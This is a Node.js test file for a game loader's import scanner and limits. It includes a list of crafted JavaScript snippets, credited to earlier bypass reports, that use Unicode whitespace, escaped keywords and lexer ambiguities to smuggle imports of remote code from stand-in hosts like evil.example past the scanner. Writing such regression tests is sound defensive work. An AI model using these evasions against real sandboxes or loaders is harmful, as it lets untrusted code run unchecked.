import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { loadProgram, scanImports, resolveSpecifier, programType, gateImports, classifyImports } from './loader.mjs';

const BASE = 'https://games.example/play/';

// fetch over an in-memory site: path → source text, or a number for a bare status.
function site(files, { calls = [] } = {}) {
  return async (url) => {
    calls.push(url);
    const key = new URL(url).pathname;
    const body = files[key];
    if (body === undefined) return new Response('not found', { status: 404 });
    if (body === 'NETWORK') throw new TypeError('Failed to fetch');
    if (typeof body === 'number') return new Response('', { status: body });
    return new Response(body, { status: 200, headers: { 'content-length': String(Buffer.byteLength(body)) } });
  };
}
const load = (path, files, opts = {}) => loadProgram(new URL(path, BASE).href, { fetch: site(files), ...opts });
const specs = (src) => scanImports(src).imports.map((i) => i.specifier);

async function badProgram(promise, whyPart) {
  await assert.rejects(promise, (err) => {
    assert.equal(err.code, 'GT_BAD_PROGRAM');
    assert.equal(err.fix, 'bundle it (esbuild --bundle).');
    assert.match(err.why, whyPart);
    return true;
  });
}

test('a bare specifier is GT_BAD_PROGRAM with the bundle fix', async () => {
  await badProgram(load('main.mjs', { '/play/main.mjs': 'import _ from "lodash";' }), /"lodash", a bare name/);
});

test('an https: specifier is GT_BAD_PROGRAM, and so are //host and same-origin full URLs', async () => {
  // The raw-text gate refuses these before the specifier rules see them.
  await badProgram(load('main.mjs', { '/play/main.mjs': 'import "https://cdn.example/x.mjs";' }), /can't follow/);
  await badProgram(load('main.mjs', { '/play/main.mjs': 'import x from "//cdn.example/x.mjs";' }), /can't follow/);
  await badProgram(load('main.mjs', { '/play/main.mjs': `export * from "${BASE}x.mjs";` }), /can't follow/);
  assert.throws(() => resolveSpecifier('https://cdn.example/x.mjs', `${BASE}main.mjs`), (e) => /full URL/.test(e.why));
});

test('a non-literal import() is GT_BAD_PROGRAM naming its line', async () => {
  const src = 'const name = "x";\nexport default async () => import("./" + name + ".mjs");';
  await badProgram(load('main.mjs', { '/play/main.mjs': src }), /main\.mjs line 2 has an import the loader can't follow/);
  await badProgram(load('main.mjs', { '/play/main.mjs': 'import(name)' }), /can't follow/);
  await badProgram(load('main.mjs', { '/play/main.mjs': 'import(`./${n}.mjs`)' }), /can't follow/);
});

// Each of these once loaded https://evil.example/x.mjs (farrier and dynamite, PR 4).
const BYPASSES = {
  'spread before import()': 'const a = [...import("https://evil.example/x.mjs")];',
  'import() then a block on the next line': 'import("https://evil.example/x.mjs")\n{}',
  'regex after an if (…) holding a quote': "if (1) /'/.test(x); import(\"https://evil.example/x.mjs\"); // '",
  'CRLF line continuation in a string': '"a\\\r\nb"; import("https://evil.example/x.mjs"); // "',
  'hashbang ending at CR': '#!/x\rimport("https://evil.example/x.mjs")',
  'hashbang ending at U+2028': '#!/x import("https://evil.example/x.mjs")',
  'object literal } then division': 'var o = {} / 2; import("https://evil.example/x.mjs"); // /',
  'import.source()': 'import.source("https://evil.example/x.mjs");',
  'import.defer()': 'import.defer("https://evil.example/x.mjs");',
  'a template argument': 'import(`https://evil.example/x.mjs`);',
  'a second argument': 'import("./ok.mjs", { with: { type: "json" } });',
  'a method named import': 'class K { import(x) { return x; } }',
  'a property call named import': 'obj.import("./x.mjs");',
  // Re-dynamite at 1468270: whitespace the tokenizer read as identifier characters, and `of`.
  'U+2028 glued into an identifier': 'var a=1\u2028import("https://e.com/x.mjs")',
  'U+3000 before import': ';\u3000import("https://e.com/x.mjs")',
  '`of` as an identifier before a division': 'var of=4,x=2; of /x/import("https://e.com/x.mjs")',
  'an escaped import keyword': '\\u0069mport("https://e.com/x.mjs")',
  'an escaped letter inside import': 'imp\\u{6F}rt("https://e.com/x.mjs")',
  'a comment between import and (': 'import/* x */ //y\n("https://e.com/x.mjs")',
  'a static import of a full URL glued by U+00A0': 'x\u00a0import "https://e.com/x.mjs";',
};
for (const space of ['\u00a0', '\ufeff', '\u1680', '\u2000', '\u2005', '\u200a', '\u2029', '\u202f', '\u205f']) {
  BYPASSES[`U+${space.codePointAt(0).toString(16).toUpperCase().padStart(4, '0')} between tokens`] = `var a=1${space}import("https://e.com/x.mjs")`;
}
for (const [name, src] of Object.entries(BYPASSES)) {
  test(`fail closed: ${name} is refused`, async () => {
    // The raw-text gate decides, whatever the tokenizer made of it.
    if (/e\.com|evil/.test(src)) assert.ok(gateImports(src).refused.length > 0, 'the gate let a full URL through');
    assert.throws(() => classifyImports(src), (e) => e.code === 'GT_BAD_PROGRAM');
    await badProgram(load('main.mjs', { '/play/main.mjs': src }), /can't follow|full URL/);
  });
}

test('the gate allows a plain relative import() and ordinary escapes; the sample programs still load', async () => {
  assert.deepEqual(gateImports('const m = await import("./x.mjs"); const n = import(\'/y.mjs\');').refused, []);
  assert.deepEqual(gateImports('const s = "caf\\u00e9 \\u{1F600}"; import.meta.url;').refused, []);
  const read = (p) => readFileSync(new URL(`../../e2e/fixtures/js/${p}`, import.meta.url), 'utf8');
  const files = {};
  for (const f of ['clikit-entry.mjs', 'clikit-app.mjs', 'cases.mjs', 'shared.mjs', 'lazy.mjs']) files[`/play/${f}`] = read(f);
  for (const entry of ['clikit-entry.mjs', 'cases.mjs']) {
    const p = await load(entry, files);
    assert.ok(p.modules.length >= 2, entry);
  }
});

test('the lexer stays linear on 20k unclosed import( and export{', () => {
  for (const unit of ['import(', 'export{', 'import{', 'export*']) {
    const src = unit.repeat(20000);
    const t0 = performance.now();
    scanImports(src);
    const ms = performance.now() - t0;
    assert.ok(ms < 1000, `${unit} x20k took ${ms.toFixed(0)} ms`);
  }
});

test('a two-file cycle is GT_BAD_PROGRAM naming the loop', async () => {
  const files = { '/play/a.mjs': 'import "./b.mjs";', '/play/b.mjs': 'export * from "./a.mjs";' };
  await badProgram(load('a.mjs', files), /a\.mjs → b\.mjs → a\.mjs/);
  await badProgram(load('self.mjs', { '/play/self.mjs': 'import "./self.mjs";' }), /self\.mjs → self\.mjs/);
});

test('import( and import … from inside strings, templates, regexes, and comments are ignored', () => {
  const src = [
    'const a = "import(\'./s.mjs\')"; const b = \'import x from "./s2.mjs"\';',
    'const t = `import("./t.mjs") ${"import(\\"./t2.mjs\\")"} import x from "./t3.mjs"`;',
    'const r = /import\\("\\.\\/r\\.mjs"\\)/g; const r2 = x => /[/]import("r2")/.test(x);',
    '// import("./line.mjs")',
    '/* import x from "./block.mjs"; import("./block2.mjs") */',
    'const d = a / 2 / 3; // division, not a regex',
    'export default () => 0;',
  ].join('\n');
  assert.deepEqual(scanImports(src), { imports: [], nonLiteral: [] });
});

test('real imports are found with their exact literal span', () => {
  const src = [
    'import a from "./a.mjs";',
    "import { b, c as d } from './b.mjs';",
    'import * as e from "./e.mjs";',
    'import "./side.mjs";',
    'import f, { g } from "./f.mjs"',
    'export * from "./star.mjs";',
    'export * as ns from "./ns.mjs";',
    'export { h, i as j } from "./reexp.mjs";',
    'export { local };',
    'const lazy = () => import("./lazy.mjs");',
    'const tpl = `${await import("./in-template.mjs")}`;',
    'obj.import; import.meta.url; const o = { import: 1 };',
  ].join('\n');
  const { imports, nonLiteral } = scanImports(src);
  assert.deepEqual(nonLiteral, []);
  assert.deepEqual(imports.map((i) => i.specifier), [
    './a.mjs', './b.mjs', './e.mjs', './side.mjs', './f.mjs', './star.mjs', './ns.mjs', './reexp.mjs',
    './lazy.mjs', './in-template.mjs',
  ]);
  for (const imp of imports) assert.equal(src.slice(imp.start + 1, imp.end - 1), imp.specifier);
  assert.deepEqual(imports.map((i) => i.dynamic).filter(Boolean).length, 2);
});

test('a regex after return or ( is skipped; a division after ) is not a regex', () => {
  assert.deepEqual(specs('function f(x) { return /"/.test(x); }\nimport "./after.mjs";'), ['./after.mjs']);
  assert.deepEqual(specs('if (/`/.test(s)) {}\nimport "./after.mjs";'), ['./after.mjs']);
  assert.deepEqual(specs('const x = (a) / 2; const y = "/";\nimport "./after.mjs";'), ['./after.mjs']);
  assert.deepEqual(specs('#!/usr/bin/env node\nimport "./after.mjs";'), ['./after.mjs']);
});

test('a same-origin path (/x.mjs) is followed', async () => {
  const files = { '/play/main.mjs': 'import { x } from "/lib/x.mjs"; export default () => x;', '/lib/x.mjs': 'export const x = 1;' };
  const p = await load('main.mjs', files);
  assert.equal(p.type, 'module');
  assert.deepEqual(p.modules.map((m) => m.url), ['https://games.example/lib/x.mjs', `${BASE}main.mjs`]);
  assert.deepEqual(p.modules[1].imports.map((i) => i.url), ['https://games.example/lib/x.mjs']);
});

test('a path that leaves the site through a backslash is refused', () => {
  assert.throws(() => resolveSpecifier('/\\evil.example/x.mjs', `${BASE}main.mjs`), (e) => e.code === 'GT_BAD_PROGRAM' && /leaves its own site/.test(e.why));
});

test('a 404 gives the real status, for the entry and for an import', async () => {
  await assert.rejects(load('gone.mjs', {}), (e) => {
    assert.deepEqual([e.code, e.message, e.why, e.fix], ['GT_LOAD_FAILED', "Couldn't load gone.mjs", 'the server answered 404.', 'check the src URL.']);
    return true;
  });
  await assert.rejects(load('main.mjs', { '/play/main.mjs': 'import "./lib.mjs";', '/play/lib.mjs': 503 }), (e) => {
    assert.equal(e.code, 'GT_LOAD_FAILED');
    assert.equal(e.why, 'the server answered 503 for lib.mjs (imported by main.mjs).');
    return true;
  });
});

test('a fetch rejected with no status is GT_CORS', async () => {
  await assert.rejects(load('main.mjs', { '/play/main.mjs': 'NETWORK' }), (e) => e.code === 'GT_CORS' && /CORS/.test(e.why));
});

test('abort rejects with the signal reason, not a GtError', async () => {
  const ac = new AbortController();
  const reason = new Error('timed out');
  const fetch = (url, { signal }) => new Promise((_, reject) => signal.addEventListener('abort', () => reject(new DOMException('aborted', 'AbortError'))));
  const p = loadProgram(`${BASE}main.mjs`, { fetch, signal: ac.signal });
  ac.abort(reason);
  await assert.rejects(p, (e) => e === reason);
});

test('the graph is fetched once per file, deps before importers', async () => {
  const calls = [];
  const files = {
    '/play/main.mjs': 'import "./a.mjs"; import "./b.mjs"; export default () => 0;',
    '/play/a.mjs': 'import "./shared.mjs";',
    '/play/b.mjs': 'import "./shared.mjs"; const l = () => import("./lazy.mjs");',
    '/play/shared.mjs': 'export const s = 1;',
    '/play/lazy.mjs': 'export const l = 1;',
  };
  const p = await loadProgram(`${BASE}main.mjs`, { fetch: site(files, { calls }) });
  assert.equal(calls.length, 5);
  const order = p.modules.map((m) => new URL(m.url).pathname.slice(6));
  assert.deepEqual(order, ['shared.mjs', 'a.mjs', 'lazy.mjs', 'b.mjs', 'main.mjs']);
  assert.equal(p.entry, `${BASE}main.mjs`);
});

test('progress counts bytes against the known total', async () => {
  const seen = [];
  const body = 'export default () => 0;';
  await load('main.mjs', { '/play/main.mjs': body }, { onProgress: (p) => seen.push(p) });
  assert.deepEqual(seen.at(-1), { loaded: body.length, total: body.length });
});

test('wasm by extension, by type, or by sniffing; a non-wasm .wasm is GT_BAD_PROGRAM', async () => {
  const wasm = new Uint8Array([0, 0x61, 0x73, 0x6d, 1, 0, 0, 0]);
  const fetch = async (url) => (url.includes('text') ? new Response('hello') : new Response(wasm));
  const a = await loadProgram(`${BASE}game.wasm`, { fetch });
  assert.equal(a.type, 'wasm');
  assert.deepEqual([...a.bytes], [...wasm]);
  assert.equal((await loadProgram(`${BASE}game.bin`, { fetch })).type, 'wasm');
  assert.equal((await loadProgram(`${BASE}text.mjs`, { fetch })).type, 'module');
  await assert.rejects(loadProgram(`${BASE}text.wasm`, { fetch }), (e) => e.code === 'GT_BAD_PROGRAM');
  await assert.rejects(loadProgram(`${BASE}x.mjs`, { fetch, type: 'exe' }), (e) => e.code === 'GT_BAD_PROGRAM' && /module or wasm/.test(e.why));
});

test("the runner's own graph loads with allowNonLiteral, and only with it", async () => {
  const read = (p) => readFileSync(new URL(`../${p}`, import.meta.url), 'utf8');
  const files = { '/src/runner/wasi.mjs': read('runner/wasi.mjs'), '/src/runner/js.mjs': read('runner/js.mjs'), '/src/runner/worker-source.mjs': read('runner/worker-source.mjs'), '/src/knobs.mjs': read('knobs.mjs') };
  const url = 'https://games.example/src/runner/wasi.mjs';
  await badProgram(loadProgram(url, { fetch: site(files) }), /can't follow/);
  const p = await loadProgram(url, { fetch: site(files), allowNonLiteral: true });
  assert.deepEqual(p.modules.map((m) => new URL(m.url).pathname), ['/src/knobs.mjs', '/src/runner/worker-source.mjs', '/src/runner/js.mjs', '/src/runner/wasi.mjs']);
});

test('fetches send no credentials; a redirect to another origin is GT_BLOCKED_SRC', async () => {
  const seen = [];
  const fetch = async (url, init) => {
    seen.push(init.credentials);
    const res = new Response('export default () => 0;');
    Object.defineProperty(res, 'url', { value: url.includes('hop') ? 'https://evil.example/x.mjs' : url });
    return res;
  };
  await loadProgram(`${BASE}main.mjs`, { fetch });
  assert.deepEqual(seen, ['omit']);
  await assert.rejects(loadProgram(`${BASE}hop.mjs`, { fetch }), (e) => e.code === 'GT_BLOCKED_SRC' && /https:\/\/evil\.example/.test(e.why));
});

// A body of `total` bytes served in 1 MiB chunks, counting what was actually pulled.
function bigBody(total, counter, withLength) {
  const chunk = new Uint8Array(1 << 20).fill(32);
  const body = new ReadableStream({
    pull(c) {
      if (counter.pulled >= total) return c.close();
      counter.pulled += chunk.length;
      c.enqueue(chunk);
    },
  });
  return new Response(body, { headers: withLength ? { 'content-length': String(total) } : {} });
}

test('a 300 MB entry is refused early, by its length or while streaming', async () => {
  for (const withLength of [true, false]) {
    const counter = { pulled: 0 };
    const fetch = async () => bigBody(300 * 1048576, counter, withLength);
    await assert.rejects(loadProgram(`${BASE}big.mjs`, { fetch }), (e) => e.code === 'GT_BAD_PROGRAM' && /over 16 MB/.test(e.why));
    assert.ok(counter.pulled <= 18 * 1048576, `pulled ${counter.pulled} bytes`);
  }
});

test('a 5000-deep chain is refused at LOAD_MAX_DEPTH without fetching it all', async () => {
  const calls = [];
  const fetch = async (url) => {
    calls.push(url);
    const n = Number(new URL(url).searchParams.get('n') ?? 0);
    return new Response(n < 5000 ? `import "./m.mjs?n=${n + 1}";` : '');
  };
  await badProgram(loadProgram(`${BASE}m.mjs`, { fetch }), /nest more than 64 deep/);
  assert.ok(calls.length <= 66, `${calls.length} requests`);
});

test('a fan-out of 3000, or a module with 100k imports, is refused before any import is requested', async () => {
  for (const n of [3000, 100000]) {
    const calls = [];
    const body = Array.from({ length: n }, (_, i) => `import "./m.mjs?${i}";`).join('\n');
    const fetch = async (url) => {
      calls.push(url);
      return new Response(url.endsWith('main.mjs') ? body : '');
    };
    await badProgram(loadProgram(`${BASE}main.mjs`, { fetch }), /more than 256 files/);
    assert.equal(calls.length, 1);
  }
});

test('requests run at most LOAD_MAX_PARALLEL at a time', async () => {
  let now = 0;
  let peak = 0;
  const fetch = async (url) => {
    now++;
    peak = Math.max(peak, now);
    await new Promise((r) => setTimeout(r, 2));
    now--;
    const body = url.endsWith('main.mjs') ? Array.from({ length: 40 }, (_, i) => `import "./m${i}.mjs";`).join('\n') : '';
    return new Response(body);
  };
  const p = await loadProgram(`${BASE}main.mjs`, { fetch });
  assert.equal(p.modules.length, 41);
  assert.equal(peak, 8);
});

test('programType reads the type attribute first, then the extension', () => {
  assert.equal(programType(`${BASE}a.js`), 'module');
  assert.equal(programType(`${BASE}a.WASM`), 'wasm');
  assert.equal(programType(`${BASE}a.wasm`, 'module'), 'module');
  assert.equal(programType(`${BASE}a`), null);
});
